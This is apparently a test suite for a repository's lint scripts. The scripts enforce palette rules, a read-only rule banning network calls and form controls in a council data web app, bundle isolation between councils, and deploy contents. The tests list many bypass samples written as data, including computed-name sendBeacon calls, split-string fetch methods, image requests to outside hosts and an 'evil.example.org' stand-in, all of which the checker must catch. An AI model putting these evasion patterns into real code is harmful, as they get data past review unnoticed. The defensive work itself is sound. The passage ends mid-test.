import assert from 'node:assert/strict'
import { test } from 'node:test'
import { findBundleProblems, namesOfOtherCouncils } from './check-bundle.mjs'
import { findDeployProblems } from './check-deploy.mjs'
import { checkCss, findBadColours, findSourceProblems } from './check-palette.mjs'
import { LABEL_WORD_ALLOWED, WEB_EXTENSIONS, checkDirs, findDataCallProblems, findDataFileProblems, findFileProblems, findR23Problems, findUploadModuleProblems, isTestFile } from './check-r23.mjs'
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { listWebSources, readLines } from './lib.mjs'
import { collectConstants, findParsedProblems } from './r23-ast.mjs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'

test('source reader: CRLF comments have the same R-23 result as LF comments', () => {
  const dir = mkdtempSync(join(tmpdir(), 'r23-crlf-'))
  const path = join(dir, 'upload.ts')
  writeFileSync(path, '// - No other method, path or header.\r\n// input (`<input type="file" ... />` on one line).\r\n')
  const lines = readLines(path)
  assert.deepEqual(lines, ['// - No other method, path or header.', '// input (`<input type="file" ... />` on one line).', ''])
  assert.deepEqual(findR23Problems('web/src/data/upload.ts', lines[0]), [])
  assert.deepEqual(findR23Problems('web/src/parts/UploadForm.tsx', lines[1]), [])
})

const SCREEN = 'web/src/screens/S02.tsx'
const DATA = 'web/src/data/source.ts'

test('palette: token colours pass in any letter case', () => {
  assert.deepEqual(findBadColours('color: #232323; background: #8ee3a8; border: #FFF'), [])
  assert.deepEqual(findBadColours('rgb(35 35 35 / var(--tw-bg-opacity))'), [])
  assert.deepEqual(findBadColours('box-shadow: 0 4px 12px rgba(10,13,10,.06)'), [])
})

test('palette: a colour outside the tokens fails in each form', () => {
  assert.deepEqual(findBadColours('color: #1A73E8'), ['#1A73E8'])
  assert.deepEqual(findBadColours('color: #abc'), ['#abc'])
  assert.deepEqual(findBadColours('bg-[#12345678]'), ['#12345678'])
  assert.deepEqual(findBadColours('color: rgb(59 130 246 / 0.5)'), ['#3B82F6'])
  assert.deepEqual(findBadColours('color: RGB(1, 2, 3)'), ['#010203'])
  assert.deepEqual(findBadColours('color: oklch(0.7 0.1 200)'), ['colour function'])
})

test('palette: a pull request reference is not a colour', () => {
  assert.deepEqual(findBadColours('// see CD#123 and href="#232323abc"'), [])
})

test('palette: default Tailwind classes, named colours and mint text fail', () => {
  assert.deepEqual(findSourceProblems('className="text-red-500"'), ['default class text-red-500'])
  assert.deepEqual(findSourceProblems('className="bg-white"'), ['default class bg-white'])
  assert.deepEqual(findSourceProblems('style="color: red"'), ['named colour red'])
  assert.deepEqual(findSourceProblems('className="text-tc-brand-mint"'), ['mint used as a text colour'])
  assert.deepEqual(findSourceProblems('className="text-tc-brand-ink bg-tc-brand-mintSoft"'), [])
})

test('r23: item action text fails', () => {
  for (const text of ['<button>List an item</button>', 'Claim this item', 'collect items', 'Remove item', 'List a new item', 'Delete listing']) {
    assert.deepEqual(findR23Problems(SCREEN, text), ['item action text'])
  }
})

test('r23: read-only text passes, and a marked sentence passes', () => {
  for (const text of ['Read only · No item actions', 'Items listed in the week', 'Handed over (recorded)']) {
    assert.deepEqual(findR23Problems(SCREEN, text), [])
  }
  assert.deepEqual(findR23Problems(SCREEN, "'You cannot list an item here.' // r23-text-ok: notice"), [])
})

test('r23: the mark does not turn off the network rules', () => {
  assert.deepEqual(findR23Problems(SCREEN, "fetch('/x') // r23-text-ok: no"), ['network call (fetch)'])
})

test('r23: network code outside the data module fails in each form', () => {
  const cases = [
    "fetch('/snapshots/x.json')",
    'new XMLHttpRequest()',
    "navigator.sendBeacon('/x')",
    'new WebSocket(u)',
    "axios.get('/x')",
    "client.delete('/x')",
    "api.post('/x', body)",
    '<form onSubmit={go}>',
    "const method = 'PUT'",
    'fetch(u, { method })',
  ]
  for (const text of cases) assert.notDeepEqual(findR23Problems(SCREEN, text), [], text)
})

test('r23: the data module may read, and may not write', () => {
  assert.deepEqual(findR23Problems(DATA, "const res = await fetch('/snapshots/index.json')"), [])
  assert.deepEqual(findR23Problems(DATA, "fetch(u, { method: 'POST' })"), [
    'write method in the data module',
    'request method or body in the data module',
  ])
})

test('r23: an outside address fails everywhere, and a namespace passes', () => {
  assert.deepEqual(findR23Problems(DATA, "fetch('https://example.com/collect')"), ['outside address', 'item action word'])
  assert.deepEqual(findR23Problems(SCREEN, 'const u = "//cdn.example.org/a.js"'), ['outside address'])
  assert.deepEqual(findR23Problems(DATA, "const u = 'https://api.trucycle.co.uk/items'"), [
    'outside address',
    'resident API or site address',
  ])
  assert.deepEqual(findR23Problems(SCREEN, '<svg xmlns="http://www.w3.org/2000/svg">'), [])
})

test('bundle: data of another council fails', () => {
  assert.deepEqual(findBundleProblems('x="CANARY-COUNCIL-B-7f3a"'), ['canary of another council'])
  assert.deepEqual(findBundleProblems('{id:"council-b"}'), ['id of another council'])
  assert.deepEqual(findBundleProblems('zone_code:"b-w03"'), ['ward code of another council'])
  assert.deepEqual(findBundleProblems('{id:"council-a",zone_code:"a-w03"}'), [])
})

// --- Review round 2: S4, S5, S6 bypasses -----------------------------------

test('bundle (S4): names, partner ids and code names of other councils fail', () => {
  assert.deepEqual(findBundleProblems('"Example City Council"'), ['name of council-b'])
  assert.deepEqual(findBundleProblems('label:"Demo District Council"'), ['name of council-c'])
  assert.deepEqual(findBundleProblems('{name:"Maple Quay"}'), ['ward name of council-b'])
  assert.deepEqual(findBundleProblems('{id:"org-b-01"}'), ['partner id of another council'])
  assert.deepEqual(findBundleProblems('"Partner · Moss Stoat"'), ['partner code name of council-c'])
  assert.deepEqual(findBundleProblems('const r=showcaseRaw.by_ward'), ['raw fixture model (showcaseRaw)'])
  assert.deepEqual(findBundleProblems('function mulberry32(a){}'), ['fixture random source (mulberry32)'])
  // The showcase council passes.
  assert.deepEqual(findBundleProblems('{id:"council-a",name:"Sample Borough Council",zone:"Alder Green",org:"org-a-01"}'), [])
})

test('bundle (S4): the names come from the fixture councils, except the showcase council', () => {
  const source = "id: 'council-a', name: 'Sample A', zones: wardList('a', ['Alpha Way']), " +
    "id: 'council-q', name: 'Other Q Council', zones: wardList('q', ['Quiet Row', `Quay End ${X}`]), partners: [{ label: 'Partner · Grey Owl' }]"
  const names = namesOfOtherCouncils(source).map(([n]) => n)
  assert.deepEqual(names, ['Other Q Council', 'Quiet Row', 'Quay End', 'Grey Owl'])
})

test('r23 (S5): each listed bypass fails outside the data module', () => {
  const cases = [
    ['const load = fetch', 'network call (fetch)'],
    ['window.fetch(u)', 'network call (fetch)'],
    ["import ky from 'ky'", 'network library'],
    ["ky.get('/x')", 'network library'],
    ["import axios from 'axios'", 'network library'],
    ["const { data } = useSWR('/x')", 'network library'],
    ['const x = new XMLHttpRequest()', 'network call (XMLHttpRequest)'],
    ["navigator.sendBeacon('/x', d)", 'network call (sendBeacon)'],
    ['new WebSocket(u)', 'network connection'],
    ['new EventSource(u)', 'network connection'],
    ['<input value={v} />', 'form control'],
    ['<textarea />', 'form control'],
    ['<select onChange={f}>', 'form control'],
    ['<form>', 'form control'],
    ['<button>Claim</button>', 'item action word'],
    ['<button>Collect</button>', 'item action word'],
    ['<button>Mark as collected</button>', 'item action word'],
    ['<a>Reserve</a>', 'item action word'],
    ['<button>Book</button>', 'item action word'],
    ['Book a collection', 'item action word'],
  ]
  for (const [text, reason] of cases) assert.ok(findR23Problems(SCREEN, text).includes(reason), `${text}: ${findR23Problems(SCREEN, text)}`)
})

test('r23 (S5): the data module may not set a method or a body, or use another client', () => {
  for (const text of ['fetch(u, { method })', "fetch(u, { method: 'GET', body })", 'const init = { body: data }', 'new XMLHttpRequest()', "import ky from 'ky'"]) {
    assert.notDeepEqual(findR23Problems(DATA, text), [], text)
  }
  // The real reader passes, and so does a comment and a key like method_version.
  assert.deepEqual(findR23Problems(DATA, "const response = await fetch(dataUrl(path), { credentials: 'same-origin', signal })"), [])
  assert.deepEqual(findR23Problems(DATA, '  // No request method is set: the default is GET. No body is ever sent.'), [])
  assert.deepEqual(findR23Problems(DATA, "for (const key of ['method_version']) {"), [])
})

test('r23 (S5): a new file in the data module fails until it is on the allow-list', () => {
  assert.deepEqual(findDataFileProblems(['web/src/data/source.ts', 'web/src/data/source.test.ts']), [])
  assert.equal(findDataFileProblems(['web/src/data/send.ts']).length, 1)
})

test('r23 (S5): app code may not import a test helper, which may mock fetch', () => {
  assert.deepEqual(findR23Problems('web/src/test/serveSnapshot.ts', "vi.spyOn(globalThis, 'fetch')"), [])
  assert.deepEqual(findR23Problems(SCREEN, "import { serveSnapshot } from '../test/serveSnapshot'"), ['app code imports a test helper'])
})

test('r23 (S5): read-only words that look like actions pass', () => {
  for (const text of ['Bulky waste collections', 'Collected by the council: see uploads', 'Booked items: none', 'const claims = 0']) {
    assert.deepEqual(findR23Problems(SCREEN, text), [], text)
  }
})

test('palette (S6): CSS named colours fail in each form', () => {
  assert.deepEqual(findSourceProblems('style={{ color: "crimson" }}'), ['named colour crimson'])
  assert.deepEqual(findSourceProblems('.x { background-color: gold; }'), ['named colour gold'])
  assert.deepEqual(findSourceProblems('.x { border: 1px solid rebeccapurple }'), ['named colour rebeccapurple'])
  assert.deepEqual(findSourceProblems("style={{ backgroundColor: 'Tomato' }}"), ['named colour tomato'])
  assert.deepEqual(findSourceProblems('<path fill="navy" />'), ['named colour navy'])
  assert.deepEqual(findSourceProblems('.x { color: transparent; color: currentColor; color: inherit }'), [])
})

test('palette (S6): gradients pass only with token colours', () => {
  assert.deepEqual(findSourceProblems('background-image: linear-gradient(90deg, crimson, gold)'), ['named colour crimson'])
  assert.deepEqual(findSourceProblems('background: radial-gradient(#123456, #8EE3A8)'), ['#123456'])
  assert.deepEqual(findSourceProblems('className="bg-gradient-to-r"'), ['gradient class bg-gradient-to-r'])
  assert.deepEqual(findSourceProblems('background-image: linear-gradient(90deg, #f0f3ed, #ddf4e3, #f0f3ed)'), [])
})

test('palette (S6): arbitrary Tailwind colour values fail', () => {
  assert.deepEqual(findSourceProblems('className="text-[tomato]"'), ['arbitrary colour value text-[tomato]'])
  assert.deepEqual(findSourceProblems('className="bg-[var(--x)]"'), ['arbitrary colour value bg-[var(--x)]'])
  assert.deepEqual(findSourceProblems('className="text-[13px] border-l-[3px] max-w-[1040px]"'), [])
})

test('palette (S6): mint as a text colour fails in source and in built CSS', () => {
  assert.deepEqual(findSourceProblems("style={{ color: '#8EE3A8' }}"), ['mint used as a text colour'])
  assert.deepEqual(findSourceProblems('.x { background-color: #8EE3A8 }'), [])
  const dir = mkdtempSync(join(tmpdir(), 'palette-'))
  const file = join(dir, 'a.css')
  writeFileSync(file, '.a{color:rgb(142 227 168 / var(--tw-text-opacity, 1))}.b{background-color:#8ee3a8}.c{color:gold}')
  const problems = checkCss([file]).map((p) => p.slice(file.length + 1))
  assert.deepEqual(problems.sort(), ['mint used as a text colour', 'named colour gold'])
})

// --- KF: the narrow upload exception of R-23 (owner decision D-38 is open) ---

const UPLOAD = 'web/src/data/upload.ts'
const FORM = 'web/src/parts/UploadForm.tsx'
const POST_LINE =
  "  const response = await fetch(`/upload/${dataset}`, { method: 'POST', headers: { 'Content-Type': 'text/csv' }, body: csv, credentials: 'same-origin', signal })"
const GUARD_LINE = "  if (!isUploadDataset(dataset)) throw new RangeError('Unknown upload dataset')"
const FILE_INPUT = '        <input type="file" id={inputId} accept=".csv,text/csv" onChange={(e) => choose(e.currentTarget.files)} />'

test('r23 (KF): the upload module may send the one POST, and is on the allow-list', () => {
  assert.deepEqual(findR23Problems(UPLOAD, POST_LINE), [])
  assert.deepEqual(findR23Problems(UPLOAD, GUARD_LINE), [])
  assert.deepEqual(findDataFileProblems([UPLOAD]), [])
  assert.deepEqual(findUploadModuleProblems(UPLOAD, ['import x', GUARD_LINE, POST_LINE]), [])
})

test('r23 (KF): the upload POST line fails in any other file', () => {
  assert.notDeepEqual(findR23Problems(DATA, POST_LINE), [])
  assert.notDeepEqual(findR23Problems('web/src/data/uploads.ts', POST_LINE), [])
  assert.notDeepEqual(findR23Problems(SCREEN, POST_LINE), [])
  assert.notDeepEqual(findR23Problems(FORM, POST_LINE), [])
})

test('r23 (KF): the upload module may not POST to another path, use another method or add another request', () => {
  const cases = [
    POST_LINE.replace('/upload/${dataset}', '/data/${dataset}'),
    POST_LINE.replace('`/upload/${dataset}`', '`/upload/${dataset}/x`'),
    POST_LINE.replace('`/upload/${dataset}`', '`/upload/${name}`'),
    POST_LINE.replace('`/upload/${dataset}`', 'url'),
    POST_LINE.replace('`/upload/${dataset}`', '`//cdn.example.org/upload/${dataset}`'),
    POST_LINE.replace("'POST'", "'PUT'"),
    POST_LINE.replace("'text/csv'", "'application/json'"),
    POST_LINE.replace(', signal })', ', signal, mode: "cors" })'),
    "  const response = await fetch(`/upload/${dataset}`, { method: 'POST', body: csv })",
    "  await fetch('/data/index.json')",
    "  navigator.sendBeacon('/upload/x', csv)",
    "  const init = { method: 'POST' }",
  ]
  for (const text of cases) assert.notDeepEqual(findR23Problems(UPLOAD, text), [], text)
  // A second POST line, or a POST before the dataset check, fails as a file.
  assert.notDeepEqual(findUploadModuleProblems(UPLOAD, [GUARD_LINE, POST_LINE, POST_LINE]), [])
  assert.notDeepEqual(findUploadModuleProblems(UPLOAD, [POST_LINE, GUARD_LINE]), [])
  assert.notDeepEqual(findUploadModuleProblems(UPLOAD, [POST_LINE]), [])
})

test('r23 (KF): only UploadForm may hold a file input, and no other input type', () => {
  assert.deepEqual(findR23Problems(FORM, FILE_INPUT), [])
  assert.ok(findR23Problems(SCREEN, FILE_INPUT).includes('form control'))
  assert.ok(findR23Problems('web/src/parts/Other.tsx', FILE_INPUT).includes('form control'))
  const bad = [
    '<input type="text" />',
    '<input value={v} />',
    '<input',
    '<input type="file"',
    '<input type="file" {...rest} />',
    '<input type="file" type="text" />',
    '<input type="hidden" name="council" />',
    '<input type="file" /><input type="text" />',
    '<textarea />',
    '<select onChange={f}>',
    '<form onSubmit={send}>',
  ]
  for (const text of bad) assert.ok(findR23Problems(FORM, text).includes('form control'), text)
  // The form may not send by itself, and may not hold item actions.
  assert.notDeepEqual(findR23Problems(FORM, "fetch('/upload/x')"), [])
  assert.ok(findR23Problems(FORM, '<button>Claim</button>').includes('item action word'))
  assert.ok(findR23Problems(UPLOAD, "const label = 'Collect'").includes('item action word'))
})

test('r23 (KG): the boundary loader of S7 is on the allow-list, and only it', () => {
  assert.deepEqual(findDataFileProblems(['web/src/data/boundary.ts', 'web/src/data/boundary.test.ts']), [])
  assert.equal(findDataFileProblems(['web/src/data/boundaries.ts', 'web/src/data/map.ts']).length, 2)
  const BOUNDARY = 'web/src/data/boundary.ts'
  assert.deepEqual(findR23Problems(BOUNDARY, "  const response = await fetch(boundaryUrl(snapshotId), { credentials: 'same-origin', signal })"), [])
  assert.deepEqual(findR23Problems(BOUNDARY, "  await fetch(url, { method: 'POST' })").length > 0, true)
  assert.deepEqual(findR23Problems(BOUNDARY, "const tiles = 'https://tile.example.org/{z}/{x}/{y}.png'"), ['outside address'])
})

// --- Review round 3, SF-3: bypasses of the R-23 check ------------------------

function webTree(files) {
  const root = mkdtempSync(join(tmpdir(), 'r23-'))
  const web = join(root, 'web')
  for (const [path, text] of Object.entries(files)) {
    mkdirSync(dirname(join(web, path)), { recursive: true })
    writeFileSync(join(web, path), text)
  }
  return web
}

test('r23 (SF-3): a dot folder or a dist folder under web/src fails, and its files are read', () => {
  const ok = webTree({ 'src/main.tsx': 'export const a = 1\n' })
  assert.deepEqual(checkDirs([ok]).problems, [])
  for (const folder of ['.hidden', 'dist', 'parts/.cache', 'screens/dist']) {
    const web = webTree({ 'src/main.tsx': 'export const a = 1\n', [`src/${folder}/x.ts`]: 'export const b = 2\n' })
    assert.ok(checkDirs([web]).problems.some((p) => p.includes('folder')), folder)
  }
  const web = webTree({ 'src/.hidden/x.ts': "fetch('/x')\n" })
  assert.ok(checkDirs([web]).problems.some((p) => p.endsWith('network call (fetch)')))
})

test('r23 (SF-3): the files that Vite can bundle are read: .css, .html, dot files, vite.config.ts, devServer.ts', () => {
  const cases = {
    'src/a.css': '@import url("https://cdn.example.org/a.css");\n',
    'src/.x.ts': "fetch('/x')\n",
    'index.html': '<form action="/x"></form>\n',
    'vite.config.ts': "const u = 'https://evil.example.org/x'\n",
    'devServer.ts': "fetch('/x')\n",
  }
  for (const [path, text] of Object.entries(cases)) {
    assert.notDeepEqual(checkDirs([webTree({ [path]: text })]).problems, [], path)
  }
})

test('r23 (SF-3): app code may not import a test file', () => {
  const cases = [
    "import { serve } from './helper.test'",
    "import { serve } from '../lib/format.test.ts'",
    "export { serve } from './a.spec'",
    "import './setup.test'",
    "import '../test/setup'",
    "const m = require('./a.test')",
    "@import './a.test.css';",
  ]
  for (const text of cases) assert.ok(findR23Problems(SCREEN, text).some((p) => p.startsWith('app code imports a test')), text)
  assert.deepEqual(findR23Problems(SCREEN, "import { formatCount } from '../lib/format'"), [])
  assert.deepEqual(findR23Problems(SCREEN, "import { latest } from '../data/contest'"), [])
})

test('r23 (SF-3): computed access to a global object fails, in the data module too', () => {
  const cases = [
    "window['fe' + 'tch']('/x')",
    "globalThis['XMLHttp' + 'Request']",
    'self[name](u)',
    'window?.[k]',
    'const w = window',
    'const { fetch: f } = globalThis',
    'Reflect.get(window, k)',
    "Object.getOwnPropertyDescriptor(globalThis, 'x')",
  ]
  for (const text of cases) {
    assert.ok(findR23Problems(SCREEN, text).includes('computed access to a global object'), text)
    assert.ok(findR23Problems(DATA, text).includes('computed access to a global object'), `data: ${text}`)
  }
  assert.deepEqual(findR23Problems(SCREEN, 'window.scrollTo(0, 0)'), [])
})

test('r23 (SF-3): an image request or a script element fails', () => {
  for (const text of ['new Image().src = u', 'const i = new Image()', 'img.src = `/x?d=${d}`', "el.setAttribute('src', u)", "document.createElement('script')", "document.createElement('img')"]) {
    assert.ok(findR23Problems(SCREEN, text).includes('request by an element'), text)
  }
  assert.deepEqual(findR23Problems(SCREEN, "const label = document.createElement('span')"), [])
  assert.deepEqual(findR23Problems(SCREEN, "const link = document.createElement('a')"), [])
})

test('r23 (SF-3): a form control made in code fails', () => {
  const cases = [
    "document.createElement('input')",
    'document.createElement("textarea")',
    'document.createElement(`select`)',
    "document.createElement('form')",
    "document.createElement('button')",
    "document.createElement('in' + 'put')",
    'document.createElement(tag)',
    "b.type = 'submit'",
    '<button type="submit">Send</button>',
    "f.requestSubmit()",
  ]
  for (const text of cases) assert.ok(findR23Problems(SCREEN, text).includes('form control'), text)
})

test('r23 (SF-3): HTML entities and escapes are decoded before the word check', () => {
  for (const text of ['<button>Cl&#97;im</button>', '<button>Cl&#x61;im</button>', '<a>Res&#101;rve</a>', "const l = 'Cl\\u0061im'", '<button>Cl{""}aim</button>']) {
    assert.ok(findR23Problems(SCREEN, text).includes('item action word'), text)
  }
})

test('r23 (SF-3): Remove, Pick up, Reserve, Book, Request, Take and Delete fail as labels', () => {
  const cases = [
    '<button>Remove</button>',
    '<button>Pick up</button>',
    '<a href="/x">Reserve</a>',
    '<Button>Book</Button>',
    '<button>Request</button>',
    '<button>Take</button>',
    '<button aria-label="Delete">x</button>',
    '<LinkButton to="/x">Request</LinkButton>',
    "label: 'Remove'",
    '      Pick up',
  ]
  for (const text of cases) assert.ok(findR23Problems(SCREEN, text).includes('item action word'), text)
  // Code that uses these words as names passes.
  for (const text of ['const deleted = 0', 'el.removeEventListener(t, f)', 'const requests = 0', 'items.take(3)']) {
    assert.deepEqual(findR23Problems(SCREEN, text), [], text)
  }
})

test('r23 (SF-3): the data module may not build a method key or pass a request init by name', () => {
  const cases = [
    "fetch(u, { ['meth' + 'od']: 'PO' + 'ST' })",
    "const init = { [key]: 'POST' }",
    'fetch(u, init)',
    'fetch(u, { ...init })',
    'await fetch(url, options)',
    'fetch.call(null, u, i)',
    'const f = fetch',
    'fetch(new Request(u))',
  ]
  for (const text of cases) assert.notDeepEqual(findR23Problems(DATA, text), [], text)
  // Type index signatures and mapped types pass.
  assert.deepEqual(findR23Problems(DATA, 'type T = { [key: string]: number }'), [])
  assert.deepEqual(findR23Problems(DATA, 'type M = { [K in Name]: Cell }'), [])
})

test('r23 (SF-3): the r23-text-ok mark does not work on a button line', () => {
  for (const text of ['<button>Claim</button> // r23-text-ok: no', '<div role="button">Claim item</div> {/* r23-text-ok: no */}']) {
    assert.notDeepEqual(findR23Problems(SCREEN, text), [], text)
  }
})

test('r23 (SF-3): a fetch call over more lines is checked as a whole in the data module', () => {
  const good = ['  const response = await fetch(dataUrl(path), {', "    credentials: 'same-origin',", '    signal,', '  })']
  assert.deepEqual(findDataCallProblems(DATA, good), [])
  const bad = [
    ['  const r = await fetch(', '    u,', '    init,', '  )'],
    ['  const r = await fetch(u, {', '    ...init,', '  })'],
    ['  const r = await fetch(u, {', "    credentials: 'same-origin',"],
  ]
  for (const lines of bad) assert.notDeepEqual(findDataCallProblems(DATA, lines), [], lines.join(' '))
  // The upload module has its own file rule (findUploadModuleProblems).
  assert.deepEqual(findDataCallProblems(UPLOAD, [GUARD_LINE, POST_LINE]), [])
})

test('r23 (SF-3): the allow-list of label words stays narrow', () => {
  assert.equal(LABEL_WORD_ALLOWED.length, 3)
  for (const text of LABEL_WORD_ALLOWED) assert.match(text, /\btake part\b|did not take the file/)
  assert.ok(findR23Problems(SCREEN, "caption: 'Take part'").includes('item action word'))
})

// --- Review round 3, minor: the Worker assets hold no showcase data ----------

function distTree(files) {
  const dir = mkdtempSync(join(tmpdir(), 'deploy-'))
  for (const [path, text] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, path)), { recursive: true })
    writeFileSync(join(dir, path), text)
  }
  return dir
}

test('deploy: a build with no data folder and no JSON passes', () => {
  const dir = distTree({ 'index.html': '<!doctype html>', 'assets/index-1.js': 'x', 'templates/a.csv': 'a,b\n' })
  assert.deepEqual(findDeployProblems(dir), [])
})

test('deploy: a data folder, a JSON or GeoJSON file, or no build fails', () => {
  assert.deepEqual(findDeployProblems(distTree({ 'index.html': 'x', 'data/index.json': '{}' })), ['data/ folder in the deploy build', 'data file data/index.json'])
  assert.deepEqual(findDeployProblems(distTree({ 'index.html': 'x', 'data/.keep': '' })), ['data/ folder in the deploy build'])
  assert.deepEqual(findDeployProblems(distTree({ 'index.html': 'x', 'assets/zones.geojson': '{}' })), ['data file assets/zones.geojson'])
  assert.deepEqual(findDeployProblems(distTree({ 'assets/a.js': 'x' })), ['no index.html: run npm run build:deploy first'])
  assert.deepEqual(findDeployProblems(join(tmpdir(), 'no-such-deploy-dir-7731')), ['no index.html: run npm run build:deploy first'])
})

// --- Review round 4, SF-2: the R-23 check reads the parsed code -------------

const S11 = 'web/src/screens/S11Definitions.tsx'
const S09 = 'web/src/screens/S09CouncilData.tsx'
const BOUNDARY = 'web/src/data/boundary.ts'

/** The problems of one file, or of one snippet as a file. */
function fileProblems(file, text) {
  return findFileProblems(file, text)
}

/** Each case is a bypass that the review found: [file, text]. All must fail. */
const SF2_BYPASSES = [
  // (a) sendBeacon by a computed name, from a screen file.
  [S11, "const nav = navigator as unknown as Record<string, (u: string, b: Blob) => boolean>\nexport function go(blob: Blob) {\n  nav['send' + 'Beacon']!('/upl' + 'oad/bulky_waste_collections', blob)\n}\n"],
  [S11, "export const go = (u: string, b: Blob) => (navigator as any)['send' + 'Beacon'](u, b)\n"],
  // (b) a form made in code, with joined names.
  [S11, "const d = document as any\nexport const f = d['create' + 'Element']('fo' + 'rm')\n"],
  [S11, "export function go(f: HTMLElement, u: string) {\n  f.setAttribute('act' + 'ion', u)\n}\n"],
  [S11, "export function go(f: HTMLElement) {\n  f.setAttribute('meth' + 'od', 'post')\n}\n"],
  [S11, "export function go(f: any) {\n  f['requ' + 'estSubmit']()\n}\n"],
  [S11, "const k = 'requ' + 'estSubmit'\nexport function go(f: any) {\n  f[k]()\n}\n"],
  // (c) a fetch init whose method and body keys are split over lines.
  [BOUNDARY, 'export async function sendRows(path: string, verb: string, payload: string): Promise<void> {\n  await fetch(path, {\n    method\n      : verb,\n    body\n      : payload,\n  })\n}\n'],
  [BOUNDARY, "export async function go(u: string, x: string) {\n  await fetch(u, { cache: 'no-store', keepalive: true, priority: 'high', mode: 'no-cors', referrerPolicy: 'unsafe-url', integrity: x, duplex: 'half', headers: { 'X-HTTP-Method-Override': 'POST' } })\n}\n"],
  [BOUNDARY, "export async function go(u: string) {\n  await fetch(u + '?_method=DELETE')\n}\n"],
  // Requests made by JSX elements.
  [S11, "export const A = ({ v }: { v: string }) => <img src={'ht' + 'tps:/' + '/x.example/p?q=' + v} alt=\"\" />\n"],
  [S11, 'export const A = ({ u }: { u: string }) => <iframe src={u} />\n'],
  [S11, 'export const A = ({ u }: { u: string }) => <link rel="prefetch" href={u} />\n'],
  [S11, 'export const A = ({ u }: { u: string }) => <object data={u} />\n'],
  [S11, 'export const A = ({ u }: { u: string }) => <embed src={u} />\n'],
  [S11, 'export const A = ({ u }: { u: string }) => <script src={u} />\n'],
  [S11, 'export const A = ({ u }: { u: string }) => <a href={u} download>Get</a>\n'],
  [S11, 'export const A = ({ save }: { save: () => void }) => <div contentEditable onInput={save} />\n'],
  // Navigation that carries data, workers and sockets.
  [S11, "export const go = (q: string) => location.assign('/upload/x?' + q)\n"],
  [S11, "export const go = (q: string) => { location.href = '/x?' + q }\n"],
  [S11, "export const go = (q: string) => location.replace('/x?' + q)\n"],
  [S11, "export const go = (d: string) => window.open('/x?' + d)\n"],
  [S11, "export const w = new Worker(new URL('./w.ts', import.meta.url))\n"],
  [S11, 'export const go = (u: string) => new SharedWorker(u)\n'],
  [S11, "export const go = () => navigator.serviceWorker.register('/sw.js')\n"],
  [S11, 'export const go = (u: string) => new WebSocket(u)\n'],
  [S11, 'export const go = (u: string) => new EventSource(u)\n'],
  [S11, 'export const go = () => new XMLHttpRequest()\n'],
  [S11, "export const go = (u: string) => import(u)\n"],
  [S11, "export const go = () => import('https://cdn.example.org/x.js')\n"],
  // A second caller of sendUpload, and an upload form that is not behind the flag.
  [S11, "import { sendUpload } from '../data/upload'\nexport const go = () => sendUpload('x' as never, new ArrayBuffer(0))\n"],
  [S11, "import * as up from '../data/upload'\nexport const go = () => up.sendUpload('x' as never, new ArrayBuffer(0))\n"],
  ['web/src/parts/index.ts', "export { sendUpload } from '../data/upload'\n"],
  [S09, "import { UploadForm } from '../parts/UploadForm'\nexport const A = () => <div><UploadForm /></div>\n"],
  [S09, "import { UploadForm } from '../parts/UploadForm'\nconst UPLOADS_ENABLED = true\nexport const A = () => <div>{UPLOADS_ENABLED ? <UploadForm /> : null}</div>\n"],
  [S09, "import { UploadForm } from '../parts/UploadForm'\nconst Form = UploadForm\nexport const A = () => <Form />\n"],
  // Item action labels.
  ...['Hand over', 'Give away', 'Hide item', 'Archive listing', 'Mark collected', 'Approve listing', 'Cancel listing', 'Edit item', 'Delete item', 'Relist', 'Withdraw listing', 'Confirm collection', 'Unpublish'].map((label) => [S11, `export const A = () => <button type="button">${label}</button>\n`]),
  [S11, 'export const A = () => <button type="button" aria-label="Hand over">x</button>\n'],
  [S11, "export const A = () => <Button>{'Give away'}</Button>\n"],
  ...['List item', 'Claim', 'Collect', 'Reserve item', 'Book collection', 'Mark as collected', 'Edit listing'].map((label) => [S11, `export const A = () => <button type="button">${label}</button>\n`]),
  // A member called by a name that the check cannot read.
  [S11, 'export function go(e: any, k: string) {\n  e.target.form[k]()\n}\n'],
  // A CSS address built at run time (a GET to any host).
  [S11, 'export const A = ({ u }: { u: string }) => <div style={{ backgroundImage: `url(${u})` }} />\n'],
  [S11, "export const A = ({ u }: { u: string }) => <div style={{ background: 'url(' + u + ')' }} />\n"],
]

test('r23 (SF-2): each bypass of review 4 fails', () => {
  for (const [file, text] of SF2_BYPASSES) assert.notDeepEqual(fileProblems(file, text), [], `${file}: ${text}`)
})

test('r23 (SF-2): the allowed patterns of the web app pass', () => {
  const allowed = [
    [DATA, "function dataUrl(path: string): string {\n  return `${import.meta.env.BASE_URL}data/${path}`\n}\nexport async function readJson(path: string, signal?: AbortSignal): Promise<unknown> {\n  const response = await fetch(dataUrl(path), {\n    credentials: 'same-origin',\n    cache: 'no-store',\n    headers: { accept: 'application/json' },\n    signal,\n  })\n  return response.json()\n}\n"],
    ['web/src/screens/S10Exports.tsx', "export function saveText(text: string, name: string): void {\n  const url = URL.createObjectURL(new Blob([text], { type: 'text/csv' }))\n  const link = document.createElement('a')\n  link.href = url\n  link.download = name\n  document.body.append(link)\n  link.click()\n  link.remove()\n}\n"],
    [S11, "export const A = ({ id }: { id: string }) => <a href={`#${id}`}>Skip to main content</a>\n"],
    [S11, 'export const A = () => <button type="button" aria-pressed={true}>Show the table</button>\n'],
    [S11, "import logoSrc from '../assets/logo.svg'\nexport const A = () => <img src={logoSrc} alt=\"\" />\n"],
    [S11, "export function A() {\n  document.title = 'Definitions'\n  return document.getElementById('x')\n}\n"],
    [S09, "import { UPLOADS_ENABLED } from '../flags'\nimport { UploadForm } from '../parts/UploadForm'\nexport const A = () => <div>{UPLOADS_ENABLED ? <UploadForm /> : null}</div>\n"],
    [S09, "export const A = () => { const base = import.meta.env.BASE_URL; return <a href={`${base}templates/a.csv`} download>Template</a> }\n"],
    [S11, "export const A = () => <p>Handed over (recorded). Items listed in the week.</p>\n"],
  ]
  for (const [file, text] of allowed) assert.deepEqual(fileProblems(file, text), [], `${file}: ${text}`)
})

test('r23 (SF-2): the web app of this repo passes the whole check', () => {
  const web = fileURLToPath(new URL('../web', import.meta.url))
  assert.deepEqual(checkDirs([web]).problems, [])
})

test('r23 (Review 4): CRLF line endings strip comments cleanly', () => {
  const dir = mkdtempSync(join(tmpdir(), 'crlf-'))
  const file = join(dir, 'sample.ts')
  try {
